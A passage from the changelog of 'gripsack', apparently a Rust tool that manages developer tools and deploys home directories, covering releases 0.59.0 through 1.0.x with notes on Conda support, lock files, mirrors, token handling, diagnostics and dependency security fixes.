from the network: GitHub API responses, Conda channel metadata and the
helper's own replies. 1.0.1 used `serde_json` 1.0.151, which is affected by
[RUSTSEC-2026-0650](https://rustsec.org/advisories/RUSTSEC-2026-0650) (deeply
nested input can overflow the stack) and
[RUSTSEC-2026-0649](https://rustsec.org/advisories/RUSTSEC-2026-0649)
(`RawValue` deserialized from a map skips validation) ([#665](https://github.com/gripsack-dev/gripsack/pull/665)).

**`grip apply --verbose` says where deployment time goes.** The single `deploy`
time is broken down into observing destinations, admitting objects to the
store, writing and committing the generation, converging each kind of
destination (links, copies, blocks, tool commands) and the final directory
syncs, each with its count ([#659](https://github.com/gripsack-dev/gripsack/issues/659)).

## [1.0.1] — Fixes from the first real 0.x → 1.0 port

A 54-tool 0.62 workspace on two Linux machines behind a corporate proxy was
ported to 1.0.0. This release fixes what that port hit. No format changes:
the file, lock and state written by 1.0.0 are read as they are.

**`grip lock` and `grip apply` say what they are doing.** Each tool is reported
on stderr as it finishes, also in a pipe, instead of one line and then silence.
With `--verbose`, each phase is timed: looking up releases, downloading,
unpacking, linking, planning and deploying the home, pruning old generations,
and each hook that runs ([#636](https://github.com/gripsack-dev/gripsack/issues/636)).

**Conda solves show what moved.** `grip lock` and `grip update` list the packages
that changed inside a Conda tool, such as `typescript 6.0.2 → 7.0.2`, even when
the tool's own version stayed the same ([#628](https://github.com/gripsack-dev/gripsack/issues/628)).

**Clearer errors:**

- A pre-1.0 JSON `gripsack.lock` gives one message (move it away, run `grip lock`),
  not thousands of TOML errors ([#625](https://github.com/gripsack-dev/gripsack/issues/625)).
- A 401 or 403 from GitHub says whether a token was sent, and which variable to
  set for that host. `grip apply` reports it as a download error (`E0305`), not a
  state-directory error ([#626](https://github.com/gripsack-dev/gripsack/issues/626)).
- A partly deleted state directory is reported as incomplete or damaged (`E0514`),
  not as written before 1.0. The help says how to finish removing it
  ([#627](https://github.com/gripsack-dev/gripsack/issues/627)).
- `grip check` reports a missing `link` or `copy` source at its manifest entry,
  even before tools are locked ([#629](https://github.com/gripsack-dev/gripsack/issues/629)).
- `grip apply --locked` keeps a download's own diagnostic: a mirror serving other
  bytes is `E0301`, not a state-directory error ([#599](https://github.com/gripsack-dev/gripsack/issues/599)).

**Also fixed:**

- Conda tools lock with a bare version prefix, such as `version = "3.13"` or
  `with = ["yaml 0.2"]`, as the reference documents ([#585](https://github.com/gripsack-dev/gripsack/issues/585)).
- A home file can link into a Conda tool declared in another environment
  ([#591](https://github.com/gripsack-dev/gripsack/issues/591)).

**Documentation.** The [reference](https://gripsack.dev/reference.html) covers moving
a 0.x home to 1.0, writing long tool declarations as `[tools.NAME]` tables (which
never changes their pins), and wrapping a tool through a stable link
([#630](https://github.com/gripsack-dev/gripsack/issues/630)).

## [1.0.0] — The rewrite: one static gripsack.toml, a lock, proved deployment

A clean break from 0.x: it reads `gripsack.toml` and nothing written by
earlier releases, and refuses a 0.x state directory (`E0502`). From here on,
the file, lock and state formats only gain additions.

**Files are never destroyed.** Fixed since rc.2 ([#586](https://github.com/gripsack-dev/gripsack/issues/586)): apply no longer removes a directory
because it sits at a name Gripsack uses. An explicit directory takeover keeps the original at a visible sibling path.
`grip status` and `grip doctor` show where to inspect it. Gripsack never
removes that backup; if another process replaced the directory during
takeover, the visible backup can differ from the earlier private archive. (D-0088)

**Conda packages can link to one another.** `grip lock` and `grip sync` now check a package's relative symbolic links against the assembled prefix, so a library link and its target can come from different packages. A dangling or escaping link still stops publication with `E0303` ([#604](https://github.com/gripsack-dev/gripsack/issues/604)).

**Also fixed since rc.2:**

- Home hooks now receive the caller's proxy and CA settings, SSH agent socket,
  user, terminal and locale. `[env]` and the hook's own `env` still take
  precedence. Changing these caller settings does not rerun a successful hook.
  See [the exact allowlist and `PATH`](docs/spec/deploy.md#hooks) ([#607](https://github.com/gripsack-dev/gripsack/issues/607)).
- An unreadable workspace path through a symlink now names the first link.
  Locking a `path:` tool through a symlink names the link and tells you to
  use the physical path inside the workspace ([#606](https://github.com/gripsack-dev/gripsack/issues/606)).

### Added

- **`grip generations`, `grip status` and `grip doctor`.** `generations` lists
  every generation with when it was made, its environment, `current`, and
  whether a rollback can reach it. `status` shows the current generation, an
  unfinished convergence, whether the lock answers the file, whether `apply`
  would change anything, and every file of yours gripsack kept with the path to
  copy it from; `status PATH` says who owns a path. `doctor` checks the state
  directory without writing to it (format, modes, manifests, missing objects,
  root files, leftovers); `--store` hashes every object again (`E0601`) and
  `--repair` removes a corrupt object, keeping the only copy of a file of yours
  ([#572](https://github.com/gripsack-dev/gripsack/issues/572)).

### Removed

- The 0.63 process code that neither the Conda helper nor hooks use: the hook
  and fact process roles, shell-body invocation, the GNU-loader path and its
  ELF reader, the serialisable process receipt and the operator-environment
  capture. The helper still runs from a sealed image in a closed environment
  ([#550](https://github.com/gripsack-dev/gripsack/issues/550)).
- `self-update`'s own HTTP stack, and the cap-std filesystem primitives carried
  from 0.63 that only it still used
  ([#501](https://github.com/gripsack-dev/gripsack/issues/501)).
- The debug-build filesystem fault controls `GRIPSACK_FS_TRACE`,
  `GRIPSACK_FS_CUT` and `GRIPSACK_FS_FAULT`, which no test used, and the host
  tests that restated the deleted 0.63 filesystem primitives over the
  in-memory filesystem ([#571](https://github.com/gripsack-dev/gripsack/issues/571)).

### Added

- **`grip plan --json` gives the plan itself**, as `plan` beside
  `diagnostics`, format 1: per destination its action, mode, kind, source,
  tool, and whether it takes over; the hooks that are due; and whether an
  apply would do anything ([#561](https://github.com/gripsack-dev/gripsack/issues/561)).

### Changed

- **`grip self-update` reaches GitHub like every other request.** It finds the
  newest release through the API's `releases/latest`, with `GH_TOKEN` when one
  is set, and downloads through the same client as `sync`: it honours
  `HTTPS_PROXY`, `ALL_PROXY`, `NO_PROXY`, `SSL_CERT_FILE` and `SSL_CERT_DIR`.
  `--version` may now name a pre-release such as `1.0.0-rc.2`, and versions
  are ordered as semver orders them, so `rc.10` is after `rc.2`
  ([#501](https://github.com/gripsack-dev/gripsack/issues/501),
  [#520](https://github.com/gripsack-dev/gripsack/issues/520)).
- **A redirect follows the mirror rules.** When upstream redirects a download
  to another host, `grip` asks that host's URL through the machine's
  `[mirrors]` too, so a network that reaches only its mirror no longer fails
  on a redirect. A redirect never gains a token
  ([#566](https://github.com/gripsack-dev/gripsack/issues/566)).
- **`grip gc` removes prepared environments nothing uses.** A directory under
  `envs/` that no project, running process or environment root names goes
  with the objects, and `--dry-run` lists it. The next `sync` makes it again
  ([#568](https://github.com/gripsack-dev/gripsack/issues/568)).
- **`grip check` in the home workspace plans the home of every environment**,
  offline and without the state directory: a hook without an interpreter
  (`E0125`), a missing `[files]` source (`E0126`), a hidden home file (`E0128`)
  or a clashing destination (`E0129`) of any machine's environment is reported
  on every machine ([#484](https://github.com/gripsack-dev/gripsack/issues/484)).
- `grip generations`, `grip status` and `grip doctor`, which this candidate
  lists and does not have, answer `E0701` with the release that brings them
  (1.0.0) and what to use until then, instead of calling the build a
  development build ([#484](https://github.com/gripsack-dev/gripsack/issues/484)).
- **`grip plan` says when it cannot tell whether a filesystem keeps permission
  bits.** Where a file reads `0777`, `plan`, which writes nothing, cannot probe
  as `apply` does: it says so, shows what `apply` does there (files compared by
  their bytes), and `plan --check` counts such a destination as a difference
  ([#561](https://github.com/gripsack-dev/gripsack/issues/561)).
- **A directory that appears where a deployed file was is kept whole.** When
  one comes out of a destination while `apply` replaces or removes the file,
  it is kept under `private/` with its name, its files and every permission
  bit recorded, and `W0510` says where, as for a file; it no longer stops the
  convergence ([#561](https://github.com/gripsack-dev/gripsack/issues/561)).
- `E0501` says when the file at a destination has the workspace's bytes and
  differs only by its executable or private bit
  ([#529](https://github.com/gripsack-dev/gripsack/issues/529)).
- `E0509`'s help line is the `chmod` to run, with the directory's path
  ([#537](https://github.com/gripsack-dev/gripsack/issues/537)).


## [1.0.0-rc.1] — A candidate for 1.0.0, to try before the formats freeze

A GitHub pre-release published from `release/1.0.0`; the installer and
`grip self-update` do not offer it. A candidate promises nothing: 1.0.0 may
refuse or misread its lock and its state directory, so run it with a scratch
`GRIPSACK_HOME` and do not commit the `gripsack.lock` it writes. The formats
freeze at the 1.0.0 tag, not here (D-0063,
[#485](https://github.com/gripsack-dev/gripsack/issues/485)).

### Changed

- **Gripsack 1.0 is a rewrite, in place.** `release/1.0.0` holds five new crates
  (`gripsack-kernel`, `-manifest`, `-engine`, `-host`, `gripsack`) and carries
  only what earns its place: the proved kernel modules and their Lean, the
  storage port, the cap-std adapter, bounded HTTPS, archive unpacking, ELF facts,
  the Conda helper path, `grip self-update` and the CI and release tooling. The
  `gripsack.ts` frontend, the IR, the executor and the undo journal are not
  carried, and 1.0 does not read the configuration or state of earlier releases.
  The development build lists the 1.0.0 commands and answers all but
  `self-update`, `init`, `check`, `lock`, `update`, `sync`, `run`, `shell`,
  `plan`, `apply`, `rollback` and `gc` with `E0701` and the release that brings the command. See the
  [scope and progress of 1.0](https://github.com/gripsack-dev/gripsack/issues/455), [#497](https://github.com/gripsack-dev/gripsack/issues/497)
  and the [wiki](https://github.com/gripsack-dev/gripsack/wiki).

### Added

- **`grip gc` frees what nothing kept needs.** It prunes generations beyond
  `--keep N` (else `[home] keep_generations`, else 5), never the current one,
  and deletes the objects that no kept generation, project, running process,
  environment or record of a displaced file names; what was taken out of
  `$HOME` stays. `--dry-run` lists what would go and writes nothing. A
  manifest or root it cannot read stops it before anything is deleted
  (`E0602`, `E0603`). `apply` prunes old generations the same way and
  deletes no object, and a generation number is never given twice.
  [#507](https://github.com/gripsack-dev/gripsack/issues/507)

- **The state directory has a `format`.** A state directory an earlier
  release wrote, or one with a `format` this release does not read, is
  refused with `E0502` and left as it is.
  [#480](https://github.com/gripsack-dev/gripsack/issues/480)

- **`grip plan`, `grip apply` and `grip rollback` deploy the home workspace.**
  `apply` stages a generation under `generations/N`, switches `current` and
  converges `$HOME` to it: links through `current/home/`, copies written
  beside their destination and exchanged into place, blocks spliced between
  markers. A file it did not write is refused with `E0501` unless
  `--take-over` names it; what is taken over or found changed is kept under
  `private/` and comes back, with all its permission bits, when the entry
  goes or a rollback reaches a generation without it. An interrupted apply
  is finished by the next command. `plan --check` exits 1 unless an apply
  would do nothing. Hooks run after the convergence, at least once for the
  home they are applied to and again until they succeed (`E0505`). A
  destination on a filesystem without permission bits is compared by its
  bytes (#416). [#481](https://github.com/gripsack-dev/gripsack/issues/481),
  [#526](https://github.com/gripsack-dev/gripsack/issues/526)

- **`conda:` tools work.** `grip lock` solves a `conda:` tool through the
  Conda helper for the glibc it is locked for, its channels routed through the
  mirrors, and records the packages; a package with activation or post-link
  scripts is named by `W0308`, and the scripts are not run. The packages are
  verified and kept once in the store, and each tool's prefix is built from
  them by hard link (a file that names the build prefix is copied and
  rewritten), so two tools that share a package share its files. `grip run`
  starts a Conda command from its prefix, so a program that finds its data
  next to `/proc/self/exe` works. The helper is not installed with `grip`: the
  first solve fetches the pinned helper of the release into the store, and
  `GRIPSACK_CONDA_HELPER` names one placed by hand
  ([#495](https://github.com/gripsack-dev/gripsack/issues/495),
  [#525](https://github.com/gripsack-dev/gripsack/issues/525),
  [#437](https://github.com/gripsack-dev/gripsack/issues/437)).

- **The command surface of 1.0.0, and one shape for every failure.** `grip
  --help` and each `grip COMMAND --help` are fixed by snapshots that are held
  against the RFC's command table. Every option has one spelling: `-C DIR`,
  `--home`, `--locked`, `--yes` and the new `--verbose`; `-e ENV` is also
  `--env ENV`; `plan` takes `--check`. Exit statuses are 0, 1 only when a
  `--check` found a difference (`self-update --check` included, when a newer
  release exists) and 2 for anything else; `run` and `shell` return the
  command's own. Every failure is a diagnostic with its code, `file:line:column`,
  the source line with a caret under what is wrong, and a help line, laid out
  as rustc lays out its own; `check --json` is the same diagnostics as one
  object. Progress (`Locking 2 tools`, and what `sync`, `run` and `shell`
  lock on the way) is written to a terminal and not to a pipe, so `grip run
  -- CMD` in a script writes what CMD writes; `--verbose` writes it anyway. A
  reserved command (`add`, `remove`, `adopt`, `env`, `hook`) says which release
  brings it and what to do until then.
  [#483](https://github.com/gripsack-dev/gripsack/issues/483),
  [#474](https://github.com/gripsack-dev/gripsack/issues/474)
- **`grip lock` and `grip update`.** `grip lock` resolves every tool the lock
  does not answer for and moves no other pin: it lists the releases of a
  `github:` tool, takes the greatest version that starts with the one you
  wrote, picks the asset for Linux x86_64 (musl unless `[defaults] libc =
  "gnu"`, or the one `asset` names), downloads it, and records its digests,
  the directory to strip and the commands it found. A `url:` tool is
  downloaded and read the same way, a `git:` tool is pinned to its commit, a
  `path:` tool to the commands `bin` names. `grip update [NAME…]` moves every
  pin, or the named ones, and prints `NAME OLD → NEW`. `--check` writes
  nothing and exits 1 when the lock would change; `lock --check` needs no
  network. `--locked` refuses instead of completing (`E0220`). `sync`, `run`
  and `shell` complete the lock first. A tool the lock keeps keeps its block
  byte for byte. `conda:` tools are solved through the Conda helper.
  [#477](https://github.com/gripsack-dev/gripsack/issues/477),
  [#505](https://github.com/gripsack-dev/gripsack/issues/505),
  [#320](https://github.com/gripsack-dev/gripsack/issues/320)
- **`[defaults] glibc`.** With `glibc = "2.28"` a download that needs a newer
  glibc is refused when it is locked (`E0224`), on any machine, and no glibc
  of the machine that locks enters the lock. Without it the locking machine's
  glibc decides (`E0223`). Lowering it under a settled lock makes `grip check`
  name, offline, every tool locked for more (`E0224`).
  [#523](https://github.com/gripsack-dev/gripsack/issues/523)
- **Download mirrors.** The `[mirrors]` of the applied home route every
  download, release list, `git:` checkout and Conda request of the machine;
  `apply` uses those of the environment it applies. The lock records
  upstream's URLs, and a download from a mirror is checked against them;
  `E0301`, `E0302` and `E0305` name the rule that routed the request.
  [#506](https://github.com/gripsack-dev/gripsack/issues/506)
- **Tools on another GitHub.** `{ github = "owner/repo", host =
  "ghe.corp.example" }` is listed and downloaded from that host's API, with
  the token of `GH_ENTERPRISE_TOKEN` when `GH_HOST` names the host.
  [#522](https://github.com/gripsack-dev/gripsack/issues/522)
- **A bare download is a command only when it is a program.** A `url:` or
  release file that is not an archive is stored executable and exposed as a
  command when it is an ELF executable or starts with `#!`; a font or a data
  file is stored as a plain file with no command.
  [#524](https://github.com/gripsack-dev/gripsack/issues/524)
- **`grip run`, `grip shell` and `grip sync`.** `grip run [-e ENV] -- CMD` runs
  one command with the tools and `[env]` values of an environment, `grip shell`
  starts your `$SHELL` in it, and `grip sync` only prepares it. What the store
  lacks is downloaded and checked against `gripsack.lock`; commands are links
  to the tools' own programs. `grip` becomes the command and does not stay
  behind, and a running tool keeps its files through `grip gc` until it and
  its children exit. A second run fetches and writes nothing. A `git:` tool
  is its locked commit, checked out with your `git` and accepted only as the
  tree the lock names; a `path:` tool runs the commands `bin` names straight
  from the workspace, as the files are now. A command completes the lock
  first unless `--locked` forbids it.
  [#476](https://github.com/gripsack-dev/gripsack/issues/476),
  [#553](https://github.com/gripsack-dev/gripsack/issues/553)
- **`GRIPSACK_SHELL` and `GRIPSACK_ROOT`.** Inside `grip shell` and `grip run`
  they name the environment (`api`, `api:cpp`, or `default` in the home
  workspace) and the workspace's directory, for a prompt to show. The README
  has the Starship snippet.
  [#513](https://github.com/gripsack-dev/gripsack/issues/513)
- **`grip` finds its workspace, and `grip init` starts one.** A command uses
  the nearest `gripsack.toml` at or above the current directory or `-C DIR`,
  else the home workspace `${XDG_CONFIG_HOME:-~/.config}/gripsack`; `--home`
  skips the search. `grip init [DIR]` writes a starter file and never writes
  over one (`E0405`); `grip init --home [DIR]` makes a directory, such as a
  fresh clone of your dotfiles, the home workspace. With no workspace, one
  error (`E0404`) says how to create either. In a project, `grip check` notes
  what is only deployed from the home workspace (`W0130`). A directory above
  the workspace that you may pass through and not list, such as a `/home` at
  mode `0711`, is no obstacle.
  [#475](https://github.com/gripsack-dev/gripsack/issues/475),
  [#547](https://github.com/gripsack-dev/gripsack/issues/547)
- **`grip` starts no process it does not need.** The machine's glibc version
  is asked of `ldd` only by a command that needs it (`sync`, `run`, `shell`,
  and locking a tool), not by `check`, `init` or `self-update`.
  [#548](https://github.com/gripsack-dev/gripsack/issues/548)
- **`gripsack.lock`, format version 1.** `grip check` reads the lock beside
  the file: another `version` is `E0201`, a tool block that cannot be used is
  `E0202`, and with `--locked` a lock that does not answer the file is
  `E0220`, naming the tools. Keys and tables a newer `grip` wrote are kept
  byte for byte. `grip lock` writes it.
  [#473](https://github.com/gripsack-dev/gripsack/issues/473)
- **`grip check` reads `gripsack.toml`.** The 1.0 schema is read in Rust, with
  nothing evaluated: every table of the RFC, tools in the short and the table
  form, environments with `extends`, `[files]`, `[hooks]`, `[home]`,
  `[defaults]` and `[mirrors]`. Every mistake is reported at once, each with a
  code (`E0101` to `E0129`), its line and column and, where there is one right
  answer, the text to write. `--json` prints the same diagnostics as one
  object. ([#463](https://github.com/gripsack-dev/gripsack/issues/463))
- **Tokens, proxies and company certificates.** `GH_TOKEN` or `GITHUB_TOKEN`
  is sent to `https://api.github.com/` and nowhere else; `GH_ENTERPRISE_TOKEN`
  or `GITHUB_ENTERPRISE_TOKEN` to the API of the host `GH_HOST` names. A token
  never goes to an asset host, a redirect target or a mirror, and is in no
  file or message. `HTTPS_PROXY`, `ALL_PROXY` and `NO_PROXY` are honoured, and
  `SSL_CERT_FILE` or `SSL_CERT_DIR` stand in for the system's trust store, for
  `git` too. A proxy is an `http://` URL, with a user and a password when it
  asks for them. When a private GitHub refuses a request, the message says
  whether a token was sent: which variable it came from, or what `GH_HOST`
  holds and what to set.
  ([#520](https://github.com/gripsack-dev/gripsack/issues/520),
  [#522](https://github.com/gripsack-dev/gripsack/issues/522))

### Removed

- **The Conda helper only solves and downloads.** It no longer builds a
  prefix, writes receipts or runs anything of a package: Gripsack hashes every
  archive the helper fetched, extracts it itself and owns the store. The
  helper is given the proxy and certificate variables and nothing else of
  your environment. ([#519](https://github.com/gripsack-dev/gripsack/issues/519))
- Explicit wheels in Conda environments. A Python package that the channels
  do not carry is installed by your own `pip` or `uv` inside a project.
  ([#467](https://github.com/gripsack-dev/gripsack/issues/467))
- Frozen Pixi lock import. Write the tool as `"conda:NAME"` with `with`, or
  keep running Pixi for that project.
  ([#472](https://github.com/gripsack-dev/gripsack/issues/472))
- The unused `griplint` crate and its 20 config-linter data packs, together
  with the weekly pack-freshness watch that opened "tables lag upstream"
  issues. No `grip` command or workspace setting used them; validate a
  config file with a `check` that runs the tool's own linter instead.
  ([#451](https://github.com/gripsack-dev/gripsack/issues/451))
- The TLAPS proofs and tooling: `specs/*Proofs.tla`, their step/frame support modules,
  the `tlaps` image stage and compose service, the evidence catalog and
  `verification/guarantees.md`. TLC models and the Lean proofs remain.
  ([#313](https://github.com/gripsack-dev/gripsack/issues/313), [#380](https://github.com/gripsack-dev/gripsack/issues/380))
- `pluginFetch`, the `gripfetch-*` fetcher-plugin host, the `plugin` fetch kind in IR
  and schema, and `[fetchers.*]` in `env.toml`/user config. Use `githubRelease`, `tarball`,
  `git` or `fileFetch`; bespoke transports belong in a `check`/build step or an external tool.
  The unused IR v9 schema files went with it.
  ([#452](https://github.com/gripsack-dev/gripsack/issues/452))

## [0.63.0] — Shell bodies you can trust before they run

### Added

- `` sh`…` `` writes multiline hook, check and task bodies for the host shell,
  so driving host tools no longer needs a pinned Bash package or an inline
  `exec(["/bin/sh", "-c", script])` string. The body runs as
  `/bin/sh -e -u -c <body>` (POSIX `sh` has no `pipefail`), the plan prints
  that command, and the `bash` literal rules apply: dedented bodies, no
  JavaScript interpolation, typed `.env()`/`.cwd()`.
  `.with(packageCommand(...))` pins an interpreter instead. Example:
  `examples/workspaces/19-host-shell-hook`.
  ([#444](https://github.com/gripsack-dev/gripsack/issues/444))

- `grip apply` now syntax-checks every `bash` hook and file-check body (with
  `bash -n`) before the generation is linked. A syntax error refuses the apply,
  leaves the current generation and your files untouched, and points at the
  offending line of `gripsack.ts`. `grip plan` and `grip check` still run
  nothing. ([#445](https://github.com/gripsack-dev/gripsack/issues/445))

### Security

- Workspace-sharing signatures now use `ed25519-dalek` 3.0 (on
  `curve25519-dalek` 5.1), which fixes RUSTSEC-2026-0620 (an arithmetic bug
  in the AVX-512 scalar-multiplication backend). The yanked `pin-project-lite` 0.2.17 is now 0.2.19.

### Documentation

- The SDK README now says how a body relaxes the fixed strict mode explicitly
  (`set +e`, `cmd || true`) and recommends a repository script deployed with
  `file()` and checked with a `pre_flip` `sh -n` for long scripts.
  ([#446](https://github.com/gripsack-dev/gripsack/issues/446))

## [0.62.0] — Upgrades without lock traps, and a store that says what it's doing

### Changed

- A grip command that has to wait for another one (an `apply`, `update` or
  `gc` in another terminal) now says so on stderr instead of hanging
  silently: `waiting for the gripsack lock (held by pid 4242: grip update)…`.
  Managed launchers still wait quietly.
  ([#422](https://github.com/gripsack-dev/gripsack/issues/422))
- `grip store-verify` names what it is scanning on stderr (`verifying 38
  generations…`, `verifying 236 native store roots…`) and ends with a summary
  line: `store: ok (284 entries verified)`, or `store: 284 entries verified,
  2 problems[, 1 repaired]`.

- After installing a new grip, `grip update --refresh` is the one step that
  re-pins its SDK in `gripsack.lock`: it rewrites only the captured
  definitions (and the lock format), resolves nothing and moves no package
  pin. The refusal on the first `plan`/`apply` now names it.
  ([#428](https://github.com/gripsack-dev/gripsack/issues/428))
- Renaming or removing an output no longer leaves its pins behind in
  `gripsack.lock`: every `grip update` (bare, for one output, or `--refresh`)
  drops pins of outputs that are no longer declared, and `--check` lists
  them. Only this machine's platform entries are pruned; another platform's
  entries may belong to a machine that still declares the output.
  ([#430](https://github.com/gripsack-dev/gripsack/issues/430))
- The first-use prompt for a `--repo <git url>` now says the repository was
  evaluated in grip's sandbox and nothing was fetched or written outside
  grip's cache. The README's Safety section documents the trust model: a
  local checkout needs no approval, the plan lists what is new, and scripts
  pass `--yes`. ([#421](https://github.com/gripsack-dev/gripsack/issues/421))

### Fixed

- Leaving `grip shell` (or `grip run --env … -- bash -i`) no longer leaves grip
  stopped: the outer shell used to print `[1]+ Stopped grip shell …`, the
  terminal was not restored and the run's store lease was never released. An
  intermittent "Stopped" when the shell *started* is fixed too.
  ([#431](https://github.com/gripsack-dev/gripsack/issues/431))
- `grip gc` and rollback work again on homes that still keep a generation
  written before 2026-09-27. Such a generation's record of a file grip took
  over used an older field name, and since then every `gc` failed with `data
  did not match any variant of untagged enum Wire`.

## [0.61.0] — Project environments where you work, and an upgrade gate

### Changed

- `grip run` and `grip shell` start in the directory you call them from, so
  `grip run --repo ~/dotfiles --env cpp -- g++ main.cpp` compiles `./main.cpp`.
  A new `--cwd <dir>` picks another directory; a missing one is refused before
  anything is evaluated or realized. Without `--repo` nothing changes: the
  repository is the current directory. `grip task` still runs in the checkout.
  [#424](https://github.com/gripsack-dev/gripsack/issues/424)
- `env` maps in `environment(...)`, `exec(...)` and `runBash(...)` (and the
  fluent `.env(name, value)`) accept a plain string as `lit(string)`; the
  emitted IR is byte-identical. A value that is neither a string nor a typed
  argument is refused with the key and the accepted forms, instead of
  `must be an object`. [#426](https://github.com/gripsack-dev/gripsack/issues/426)

### Added

- `grip check`, `grip run` and `grip shell` warn (W301, never an error) when a
  Conda C/C++ compiler environment is locked with a `sysroot_linux-64` older
  than glibc 2.34 on a host with glibc 2.34 or newer. Such a toolchain realizes
  but `g++ main.cpp` fails to link (`undefined reference to
  dladdr@GLIBC_2.2.5`); the warning names the pin that fixes it. New example:
  `examples/workspaces/18-conda-cxx-toolchain`.
  [#425](https://github.com/gripsack-dev/gripsack/issues/425)

### Fixed

- `grip self-update --check --version X.Y.Z` no longer announces a version
  that was never published. An explicit version is confirmed against this
  platform's release asset (its checksum file; no tarball is downloaded) and
  exits non-zero with "not found" otherwise. Unreachable release metadata is
  an error, never "available".
  [#379](https://github.com/gripsack-dev/gripsack/issues/379)
- A grip built from source no longer evaluates with a stale SDK left by a
  release of the same version: the embedded frontend is materialized under
  `frontend/ts-<version>-<content digest>/`.
  [#427](https://github.com/gripsack-dev/gripsack/issues/427)

### Verification

- New upgrade gate in the release smoke: the previous published release
  (pinned by checksum in `.ci/pilot.json`) applies a fixture workspace with a
  release package, a Conda environment, a managed launcher, copied, linked and
  managed-block files and two generations; the candidate then replaces that
  binary in place and must plan no changes, apply as a no-op, run the
  launcher, pass `store-verify`, roll back to the old release's generation and
  `gc`. Calibrated on real releases: 0.58.0 → 0.59.0 fails with the #414
  receipt error, 0.59.0 → 0.60.0 and 0.60.0 → 0.61.0 pass.
  [#417](https://github.com/gripsack-dev/gripsack/issues/417)

## [0.60.0] — Upgrading from 0.58 works again

### Fixed

- A store written by an earlier release no longer blocks `grip check`, `plan`
  or `apply` after upgrading to 0.59. Conda and Pixi packages were refused with
  "same package identity names a different producer/runtime/command receipt"
  because 0.59 records more detail about the system libraries a prefix needs.
  That detail is measured again from the hash-pinned prefix on every run, so
  package reuse now compares only the fields that define the package (platform,
  materialization, prefix, closure, platform-library policy). No store cleanup
  is needed. [#414](https://github.com/gripsack-dev/gripsack/issues/414),
  [#413](https://github.com/gripsack-dev/gripsack/issues/413)
- A refused package receipt names the output, its store path and the fields
  that differ, instead of a bare `workspace` error with no span.
  [#415](https://github.com/gripsack-dev/gripsack/issues/415)

### Verification

- Receipts written by 0.58 for a real Conda environment are checked in as test
  fixtures; reuse must accept them and still tell different prefixes apart.

## [0.59.0] — Dogfooding: no approval step, fast launchers, wider Conda

### Changed

- Digest-bound source/policy approval is gone. Running grip on a repository on
  your disk is consent, so editing it no longer invalidates anything and
  `grip trust add`/`inspect`, `trust.toml` and `GRIPSACK_TRUST_ALL` handling are
  removed (stale trust files are ignored). `grip plan` now lists new hook
  bodies, new fetch domains and destinations outside `~`; `grip apply`
  confirms on a terminal only when such items appear, and the global `--yes`
  covers scripts and CI. A `--repo <git url>` is trusted on first use, once per
  origin URL; `grip trust list`/`remove <url>` manage those records.
  [#409](https://github.com/gripsack-dev/gripsack/issues/409)
- Managed launchers no longer re-hash every package payload or stat-walk every
  file on each exec; they admit only the invoked command against its sealed,
  hash-addressed payload. About 190 ms → 55 ms per exec for a 30-package
  environment. Tamper detection for the rest of a payload moved to
  `grip store-verify`; a tampered invoked executable is still refused.
  [#402](https://github.com/gripsack-dev/gripsack/issues/402)
- `symlinkTo` over an `artifactFile`/`artifactTree` selector now links into the
  realized package instead of publishing a copy, so `$ORIGIN` rpaths and
  prefix-relative runtime directories keep working (conda `tmux`, `helix`).
  The package stays retained by the generation; tracked copies still copy.
  [#403](https://github.com/gripsack-dev/gripsack/issues/403)

### Added

- Conda packages that ship `etc/conda/activate.d/*.sh` scripts (libxml2-16 via
  clang/llvm and lxml, libglib via matplotlib) are admitted. The scripts are
  never executed: a deterministic shell-subset interpreter evaluates their
  exports from the verified installed prefix, ambient variables unset. The
  variables apply in profile activation, `grip run`/tasks and command wrappers
  (the declaring environment overrides them) and are named when the package is
  built. Scripts outside the subset, `pre-link`/`post-link`/`pre-unlink`
  scripts, and non-`.sh` activation files are still refused, naming the script
  and the packages that require it.
  [#405](https://github.com/gripsack-dev/gripsack/issues/405)
- An environment whose target omits `abi` admits ABI-specific members such as an
  `abi: "gnu"` package that needs `hostRuntime`; an environment that declares an
  ABI still requires it exactly.
  [#407](https://github.com/gripsack-dev/gripsack/issues/407)

### Fixed

- A conda `gcc`/`gxx` environment no longer fails with E128 on
  `libselinux.so.1`: files under a `sysroot/` target tree are not scanned as host
  executables, and a refused system library names the file that needs it.
  [#406](https://github.com/gripsack-dev/gripsack/issues/406)
- Published store directories are sealed read-only, so running a tool from the
  store (Python writing `__pycache__`) can no longer corrupt an entry and fail
  the next apply. `grip gc` and `store-verify` repair remove sealed trees.
  [#404](https://github.com/gripsack-dev/gripsack/issues/404)
- I/O failures name the path, the output and its declaration: a command path
  missing from an artifact, a dangling symlink above a destination (now a
  conflict) and raw filesystem errors. Diagnostics are logged with their code
  and span, and `grip check --json` carries their labels.
  [#401](https://github.com/gripsack-dev/gripsack/issues/401)
- Diagnostics name the output they belong to, and spans point at the caller of
  an authoring helper (`release("hunk", …)`) instead of inside the helper. A
  conda closure refusal names the file that needs the missing library.
  [#408](https://github.com/gripsack-dev/gripsack/issues/408)
- The `api.github.com` fetch budget depends on authentication (anonymous: 1/min
  with a burst of 5, matching GitHub's 60/h; authenticated: 30/min), every
  response's `x-ratelimit-*` headers feed the persisted budget, `grip update`
  skips settled tag-pinned releases, and release metadata is cached per run.
  [#411](https://github.com/gripsack-dev/gripsack/issues/411)
- `hostPath("~/…")` expands like file destinations instead of failing at apply.
  [#410](https://github.com/gripsack-dev/gripsack/issues/410)
- A publishing Conda or Pixi update no longer drops the reference that keeps
  a previously built output usable after `grip gc`. If a multi-output update
  fails, the old lock's retained archives remain available offline. A successful
  update protects the new lock without making superseded archives permanent.
  [#375](https://github.com/gripsack-dev/gripsack/issues/375)
- Recovery no longer treats seeing a foreign edit as proof that it survived
  power loss. Before discarding a leaf's undo record it seals the observed
  file or symlink and its name. A failed barrier or changed identity keeps
  the evidence for another recovery attempt. [#364](https://github.com/gripsack-dev/gripsack/issues/364)
- A legal destination name at the filesystem's component limit no longer
  prevents journaled file or symlink installation and restoration. The
  temporary name stays in the same directory without embedding the basename.
  [#363](https://github.com/gripsack-dev/gripsack/issues/363)
- A workspace can declare its only output conditionally on a read-only
  probe. A provisional empty round waits for the answer; a genuinely empty
  final workspace still fails. [#371](https://github.com/gripsack-dev/gripsack/issues/371)
- `grip check` diagnoses missing or wrong-kind captured task inputs at their
  declarations, including in JSON output. It does not build packages or run
  the task to check those paths. [#372](https://github.com/gripsack-dev/gripsack/issues/372)
- `grip doctor` leaves recovery evidence untouched. It reports an unreadable
  prior, invalid current manifest or unusable Deno as a blocker instead of
  saying the workspace is ready. It does not fetch Deno, materialize the
  editor SDK or create a run log to make that diagnosis.
